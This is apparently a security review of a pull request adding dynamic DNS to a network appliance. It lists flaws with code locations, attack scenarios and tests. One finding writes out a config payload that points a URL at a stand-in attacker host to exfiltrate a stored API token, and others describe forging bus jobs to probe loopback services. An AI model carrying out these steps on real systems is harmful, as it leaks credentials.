# andaru#286, lens `security`: discovery report

Nothing was run; every verdict is from reading. Pre-walk subagent ran and its list was used as a cross-check
(it pointed at C1 and C5 independently; its entry 15, "no ddns case in views.go", is wrong: `viewObject` gained
`*ddnsEntry`). No private copy was made.

## 1. Candidates

### C1. Add-ons may be granted `ddns-update/#` and `ddns-result/#`: secrets readable, jobs and results forgeable
- Reach: `supported` (an add-on whose manifest asks for the grant) / `hostile` (a malicious or compromised add-on). Confidence: `likely`.
- Where: `internal/bus/addons.go:28-37` (`forbiddenAddonPublishRoots`, `forbiddenAddonSubscribeRoots`) and
  `internal/addon/manifest.go:1136-1145` (`forbiddenBusPublish`, `forbiddenBusSubscribe`); neither is touched by the
  PR. New topics: `internal/ddns/ddns.go:41-42`; job with secrets published at `internal/engine/ddns.go:407-408,314`.
- What is wrong: both deny-lists name `acme-order`, `acme-result`, `alias-fetch`, `delivery`, and so on, but not
  `ddns-update` or `ddns-result`. The lists are deny-lists, so a new credential-carrying topic is open to add-ons
  until someone adds it.
- Scenario and consequence:
  1. Subscribe `ddns-update/#`: the add-on receives every job, which holds `Secrets` in clear (Cloudflare,
     Hetzner, DigitalOcean tokens, Porkbun keys, TSIG key, Custom passwords). Jobs are re-published at every
     check (5 minutes), address change and retry, so the add-on need not be listening at a special moment.
  2. Publish `ddns-update/<id>`: `handleDDNS` (`internal/outbound/ddns.go:286-301`) checks topic shape, `job.Entry`,
     type and ID only, never the publisher. A forged `custom` job with `allowPrivateAddress: true` and any URL,
     headers and body makes andaru-outbound send arbitrary HTTP requests to private and loopback addresses; a forged
     `rfc2136` job sends UDP/TCP to any address and port. `Expires` is the forger's choice.
  3. Publish `ddns-result/<id>`: `ddnsCoordinator.handle` (`internal/engine/ddns.go:456-526`) accepts any result
     whose `Request` equals the pending job ID, which the add-on learned from step 1. A forged `ok` result marks
     the address published, so the real one is never sent; a forged `stop: true` holds the entry until its config
     changes and raises a notification with attacker-chosen text.
- Reasoning: the ACME topics carry the same class of data and are listed in both places; the comment in
  `addons.go` calls the list a mirror of the manifest rules. Nothing in `internal/addon` mentions `ddns`.
- Would settle it: a manifest test with `subscribe: ddns-update/#`, and `bus.SetClient` with that grant.

### C2. RFC 2136: an unsigned reply is accepted as authentic
- Reach: `hostile` (on-path between the box and the DNS server, or off-path UDP spoofing that guesses the ID and port). Confidence: `likely` (library source read, not executed).
- Where: `internal/ddns/rfc2136.go:414-432`.
- What is wrong: miekg/dns v1.1.73 `client.go:267` verifies TSIG only `if t := m.IsTsig(); t != nil`. A reply
  with no TSIG record returns `err == nil`. The code then trusts `reply.Rcode`. The PR text says "a failed TSIG
  check" is a stop answer; a missing signature is not a failed check.
- Scenario and consequence:
  - Forged unsigned `NOERROR`: the entry is recorded as published (`Published`, `PublishedAt`), no retry until the
    address changes or `forceAfter`. The name keeps pointing at the old address, which may by then belong to
    someone else.
  - Forged unsigned `REFUSED`/`NOTAUTH`/`NOTZONE`: `Stop`, the entry is held until its hash changes or an operator
    presses Update now. One packet turns dynamic DNS off.
  - Forged reply with a bad TSIG: `dns.ErrSig` and friends are also mapped to `Stop: true` (line 422-423), same
    persistent hold from one packet.
- Would settle it: in-process server that answers without `SetTsig`; expect an error, observe `OK`.

### C3. Job credentials are written to the bus log (`bus.db`) at every job
- Reach: `default`. Confidence: `sure` on the mechanism, `suspicion` on whether the project accepts it.
- Where: `internal/engine/ddns.go:314` (`c.publish(ddns.Topic(e.ID), payload, true)`), job built at 407-408;
  durable consumer at `internal/outbound/outbound.go:129`.
- What is wrong: `bus.Publish(..., durable=true)` inserts the payload into the SQLite `events` table
  (`internal/bus/bus.go:245-246`). `internal/acme/acme.go:27-28` and `outbound.go` ("an order carries credentials,
  so it is never in the bus's log") state the opposite rule for the same DNS provider tokens. Notification
  delivery jobs do persist credentials, by a recorded design decision, so the project has both precedents.
- Consequence: provider tokens and TSIG keys sit in `bus.db` in clear. Prune removes only events every consumer
  is done with (`internal/bus/consumer.go:351`), so one lagging or detached consumer keeps them up to the 7 day
  retention; SQLite does not zero freed pages; a store that fails to open is renamed to
  `bus.db.unreadable-<time>` and kept. Jobs repeat every 5 minutes for check sources, so the log always holds
  copies. Anything that copies the state directory (support bundle, disk image) carries them.
- Would settle it: `sqlite3 bus.db 'select payload from events where topic like "ddns-update/%"'` after one job.

### C4. `configuration.write` alone can exfiltrate stored DDNS secrets (keep with `{}`, repoint)
- Reach: `hostile` (an account or API token with `configuration.write` but not `backups.exportSecrets`). Confidence: `likely`.
- Where: `internal/config/ddns.go:71-84` (`prepareDDNS`), `internal/ddns/custom.go:138-141,165` (template expansion of `{secret.*}` into the URL).
- What is wrong: a secret written as `{}` keeps the stored value, with no tie to the destination it was stored
  for. Secret names are free for Custom and the validator only checks that provider-required names match.
- Scenario: PUT the entry with `provider: custom`, `secrets: {"apiToken": {}}`,
  `settings.url: "https://attacker.example/?t={secret.apiToken}"`. The hash changes, the entry runs at once
  (and on Update now), and outbound sends the Cloudflare token to the attacker. Same for a Custom entry whose URL
  is changed while its `password`/`token` is kept.
- Consequence: the write-only property of secrets is void for this collection; secrets leave without the
  `secret.exported` audit action. Whether other collections (notification webhooks) already allow this was not
  checked; if they do, this widens an existing gap to DNS zone credentials.
- Would settle it: config test that changes provider or URL with `{}` and expects a validation fault.

### C5. RFC 2136 ignores the public-only guard and has no opt-in
- Reach: `supported` / `hostile` (needs `configuration.write`, or a forged job as in C1). Confidence: `sure`.
- Where: `internal/ddns/rfc2136.go:38,76-82` (`Update(ctx, _ *Net, ...)`, own `dns.Client`); validation at `internal/config/ddns.go:228`.
- What is wrong: Custom needs `allowPrivateAddress` to reach non-public addresses; RFC 2136 dials whatever
  `server` and `port` (1-65535) say, including loopback and link-local, over UDP then TCP, with no flag. The
  source-address binding (`Target.Local`) is also ignored.
- Consequence: andaru-outbound becomes a sender of DNS UPDATE datagrams to any host and port the box can reach,
  including services bound to 127.0.0.1. The reply's rcode and error text (`read udp a->b: ...`) come back through
  `/api/v1/status/ddns`, so a `status.read` holder sees whether a port answered: a small internal port probe.
  Designed for LAN servers, so the gap is the missing explicit opt-in and loopback/link-local exclusion.

### C6. Redaction misses secrets that are cut, transformed or short
- Reach: `supported` (a Custom endpoint, or check service, that echoes the request). Confidence: `likely` for the cut, `suspicion` for the rest.
- Where: `internal/ddns/ddns.go:147,263-270,273-284`; `internal/ddns/custom.go:198,202,210`.
- What is wrong:
  1. `snippet` cuts the answer to 200 bytes inside `customSend`; `redact` runs afterwards in `Run`. A secret that
     straddles byte 200 is no longer a full match, so its first part stays in clear.
  2. Only the exact value is replaced. An endpoint that echoes the request shows the URL-escaped form
     (`url.QueryEscape` changes `+`, `/`, `=`, space), the JSON-escaped form, or `base64(user:password)` of basic
     auth. None matches.
  3. Values shorter than 3 bytes are never redacted.
  4. `snippet` replaces control characters before redaction; a secret holding one no longer matches.
- Consequence: secret material reaches `ddns-state.json`, both journals (`reason`, `error`), the notification
  detail (and from there every notification channel), and `GET /api/v1/status/ddns`, which needs only
  `status.read`.
- Would settle it: httptest server that answers 500 with 190 filler bytes then the token.

### C7. Engine trusts result fields from andaru-outbound unchecked
- Reach: `hostile` (compromised outbound, or C1). Confidence: `likely`.
- Where: `internal/engine/ddns.go:499-513`.
- What is wrong: `o.Address` is stored as `Current` and `Published` without parsing; `o.Error` is stored with no
  length bound (only the bus's 512 KiB payload limit). Outcomes for a family the job did not carry are applied.
- Consequence: arbitrary strings in `ddns-state.json`, in the status API and the journal; state file rewritten
  with up to 1 MiB per entry on every schedule. The engine is the privileged, network-less side; outbound is the
  exposed one, so this is the trust boundary.

### C8. One provider 401/403 (or DuckDNS `KO`) holds an entry forever
- Reach: `supported`. Confidence: `suspicion`. Outside lens (availability).
- Where: `internal/ddns/api.go:31-46`, `internal/ddns/duckdns.go:59-60`, hold at `internal/engine/ddns.go:395-396`.
- Scenario: a provider-side WAF or rate limiter answers 403 once (Cloudflare does for bursts). The entry is held
  until the config changes. `zoneErr` decides by substring match on `"status 401"`/`"status 403"` in the error
  text. Consequence: DNS silently stops following the address after a transient refusal; a notification is the
  only sign.

### C9. Public-only guard: local and site-local addresses count as public
- Reach: `hostile` (needs `configuration.write`). Confidence: `suspicion`. Moved code, new callers.
- Where: `internal/dnsapi/dnsapi.go:57-88`.
- What is wrong: `fec0::/10` (deprecated site-local) passes `IsGlobalUnicast` and is not `IsPrivate`, nor in the
  list. The box's own public WAN address is "public", so a Custom URL or check service aimed at it reaches any
  local service bound to the wildcard address without `allowPrivateAddress`.
- Would settle it: `Public(netip.MustParseAddr("fec0::1"))`; a listener on `0.0.0.0` and a URL with the WAN address.

### C10. Custom body is raw-expanded unless the Content-Type is JSON
- Reach: `supported`. Confidence: `sure` on behaviour, `suspicion` on harm.
- Where: `internal/ddns/custom.go:147-163`.
- What is wrong: for `application/x-www-form-urlencoded` bodies a secret or value containing `&`, `=`, `+` or `%`
  changes the form's structure. The PR text says each template is "escaped for its context". Only the operator's
  own secret is involved, so the effect is a wrong or extra parameter sent to their provider, not a gain for a
  third party. Header values are raw too; CR and LF are refused.

## 2. Inventory

Obligations: O1 meaning, O2 authorised, O3 nothing private leaves, O4 not trusted for place, O5 cost bounded,
O6 parsers, O7 failure denies.

| # | Row | Verdict |
|---|---|---|
| 1 | Config write `/api/v1/config/ddns` (schema, `validateDDNS`, `CheckCustom`) | O1 holds: hostname regex, URL host cannot hold a placeholder (Go's `url.Parse` rejects `{` in a host), userinfo and fragment refused, header names `^[A-Za-z0-9-]{1,64}$`. O2 holds: `security.go` routes, `configuration.write`. O3 fails: C4. O5 holds: 256 entries, 16 headers, 8 secrets, lengths bounded. O6 holds: `DisallowUnknownFields`, regex compiled with RE2. |
| 2 | Secrets: `prepareDDNS`, `ddnsSecretFields`, views, hash | O3: views go through `acmeView` (secret refs only); hash uses versions, not values. Keep-with-`{}` fails: C4. Backup schema kinds extended, not examined further. |
| 3 | Engine job build and publish (`job`, `schedule`) | O3 fails: C3 (durable log), C1 (add-on subscribers). O5 holds: one pending job per entry, backoff, 10 s Update-now limit. |
| 4 | Bus grants (`events.go:67`, `bus/addons.go`, `addon/manifest.go`) | O2 fails: C1. Outbound's own grants are minimal and correct. |
| 5 | Outbound `handleDDNS` | O2/O4 fail: publisher not checked (C1). O3 holds: payload never logged, errors redacted first. O5 holds: 4 slots, deadline at `Expires`, 30 s client timeout. O7 holds: unreadable or expired job is skipped and acked. |
| 6 | `ddnsClient` / `dnsapi.Client` / `PublicOnly` | O1 holds: check on the dialed address after resolution, proxy off, redirects refused, TLS verified. Gaps: C9. |
| 7 | Check services (`check`, `checkOne`) | O6 holds: 1 KiB read, address parsed, family and `Public` enforced, https only, public-only client. O4: the service decides the published address by design. |
| 8 | Custom provider (`customSend`) | O1: URL placeholders query-escaped, cannot change host, scheme rechecked after expansion; body and headers raw (C10). O3: C6. O6 holds: 64 KiB read, snippet 200 bytes, control characters replaced. |
| 9 | RFC 2136 | O2/O4 fail: C2. O1/O5: C5. Names validated; timeouts 10 s. |
| 10 | DuckDNS | O3 holds: token in the query, `unwrapURL` strips it on every error path, answer read is 1 KiB. O7: `KO` is a stop (C8). |
| 11 | Cloudflare, Hetzner, DigitalOcean, Porkbun | O1 holds: IDs and names path- or query-escaped, numeric IDs formatted. O3 holds: `Call` errors carry status only. O5 holds: zone walk bounded by label count and job deadline; 1 MiB read. O7: C8. |
| 12 | Engine `handle` (results) | O4 fails: C7, C1. Unknown entry or non-matching request dropped: holds. |
| 13 | State file `ddns-state.json` | O3: mode 0600 via `writeFileAtomic`; holds error text, see C6. Unreadable file starts empty: everything is re-sent once, acceptable. |
| 14 | Status API `GET /api/v1/status/ddns` | O2 holds (`status.read`). O3: exposes names, hostnames, addresses and provider error text to `status.read`; error text can carry C6 residue. |
| 15 | Update now `POST /api/v1/ddns/{id}/update` | O2 holds: `configuration.write`, verified actor, ID regex, audited before acting. O5 holds: 10 s per entry; `asked` grows only for existing enabled IDs. O7 holds: audit unavailable refuses. |
| 16 | Notifications (`tell`) | O1 holds: `notify.Subject`/`Detail` clean and cut. Remote text reaches channels, bounded. `Requires: configuration.read`. |
| 17 | `host.ReadLinks` new fields, prefix view | Local kernel data; parsed with `netip`. No issue found. |
| 18 | CLI `andaru ctl ddns [update ID]` | ID matched against the object pattern before it enters the path. Holds. |
| 19 | Audit layout v5, SQLite DDL | Fixed strings; target validated as `ddn_` ID. Holds. Migration not examined. |
| 20 | `openapi.json`, man pages, docs, systemd unit description | Text only; unexamined beyond the diff. |

## 3. Outside my lens

- `errors.Join` of check-service errors puts a newline in `Outcome.Error`; display only.
- `Run` calls `p.Update` with `p == nil` only when `due` is non-empty, which the `!ok` branch prevents; fine, but fragile.
- Combined Custom requests and DuckDNS report one outcome for every family in `all`, including a family whose check was merely "unchanged".
- Header name `Host` set through `headers` is ignored by Go's client; the operator sees no error.

## Not checked

- Nothing executed: C2, C6 and C9 rest on reading (miekg/dns v1.1.73 source in the module cache was read for C2).
- Whether other collections share the C4 pattern; how add-on manifests are approved by the operator (affects C1 reach).
- `backup-secret-schema.json`/`secret-schema.json` restore paths, the audit migration, `openapi.json`, tests, web UI rendering of status text.
- Whether the bus lets an add-on attach as a durable consumer or only as a live subscriber (C1 holds either way).
- systemd sandbox of `andaru-outbound` (address families, which bounds C5).
